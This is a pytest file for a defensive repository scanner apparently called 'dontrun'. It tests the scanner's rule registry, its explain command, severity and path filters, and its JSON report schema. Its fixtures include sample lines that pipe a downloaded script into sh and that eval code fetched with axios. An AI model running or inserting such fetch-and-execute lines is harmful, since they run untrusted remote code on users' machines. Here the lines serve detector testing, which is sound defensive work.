"""Milestone 4: the rule registry, `explain`, filters and the JSON schema."""

import json
import os
import re
from pathlib import Path

import jsonschema
import pytest
from conftest import Scan, build_repo, commit_files, files_under, rules, write_files

from dontrun.cli import run
from dontrun.rules import RULES, to_markdown

ROOT = Path(__file__).parent.parent
SCHEMA = json.loads((ROOT / "docs" / "schema.json").read_text())


def test_every_rule_is_used_in_the_source() -> None:
    source = "".join(p.read_text() for p in (ROOT / "src" / "dontrun").rglob("*.py"))
    unused = [r for r in RULES if source.count(f'"{r}"') < 2]
    assert unused == []


def test_every_rule_id_in_the_source_is_registered() -> None:
    source = "".join(p.read_text() for p in (ROOT / "src" / "dontrun").rglob("*.py"))
    used = set(
        re.findall(r'"((?:git|npm|python|editor|ai|content|ioc|zip|fake)-[a-z0-9-]+)"', source)
    )
    assert used - set(RULES) == set()


def test_rules_doc_is_current() -> None:
    assert (ROOT / "docs" / "rules.md").read_text() == to_markdown()


def test_explain_lists_rules(capsys: pytest.CaptureFixture[str]) -> None:
    assert run(["explain"]) == 0
    out = capsys.readouterr().out
    assert all(rule in out for rule in RULES)


def test_explain_one_rule(capsys: pytest.CaptureFixture[str]) -> None:
    assert run(["explain", "git-hook"]) == 0
    assert RULES["git-hook"].fix in capsys.readouterr().out


def test_explain_unknown_rule_exits_3(capsys: pytest.CaptureFixture[str]) -> None:
    assert run(["explain", "no-such-rule"]) == 3
    assert "no rule named" in capsys.readouterr().err


def test_report_matches_schema(upwork_zip: Path, scan_json: Scan) -> None:
    code, report = scan_json(upwork_zip)

    assert code == 2
    assert report["schema_version"] == 1
    jsonschema.validate(report, SCHEMA)


def test_clean_report_matches_schema(clean_repo: Path, scan_json: Scan) -> None:
    _, report = scan_json(clean_repo)

    jsonschema.validate(report, SCHEMA)


MIXED = {
    "install.sh": "#!/bin/sh\ncurl -fsSL https://example.com/i.sh | sh\n",
    "src/a.js": "axios.get(u).then((r) => eval(r.data));\n",
    "vendorish/b.js": "axios.get(u).then((r) => eval(r.data));\n",
}


def test_min_severity_hides_warnings(tmp_path: Path, scan_json: Scan) -> None:
    root = write_files(tmp_path / "p", MIXED)

    code, report = scan_json(root, "--min-severity", "critical")

    assert code == 2
    assert {s for s, _, _ in rules(report)} == {"critical"}


def test_exit_code_follows_what_is_shown(tmp_path: Path, scan_json: Scan) -> None:
    root = write_files(tmp_path / "p", {"install.sh": MIXED["install.sh"]})

    code, report = scan_json(root, "--min-severity", "critical")

    assert code == 0
    assert report["findings"] == []


def test_exclude_drops_matching_paths(tmp_path: Path, scan_json: Scan) -> None:
    root = write_files(tmp_path / "p", MIXED)

    _, report = scan_json(root, "--exclude", "vendorish/*", "--exclude", "*.sh")

    assert {p for _, _, p in rules(report)} == {"src/a.js"}


def test_budget_exhausted_on_branches(tmp_path: Path, scan_json: Scan) -> None:
    repo = build_repo(tmp_path / "repo", with_hooks=False)
    files = {p: d for p, d in files_under(repo).items() if not p.startswith(".git/")}
    for i in range(3):
        files[f"src/big{i}.js"] = os.urandom(300 * 1024).hex().encode()
    commit_files(repo, files, branch="huge")

    code, report = scan_json(repo, "--max-total-size", "1")

    assert code == 1
    assert ("warning", "git-budget-exhausted", ".git") in rules(report)
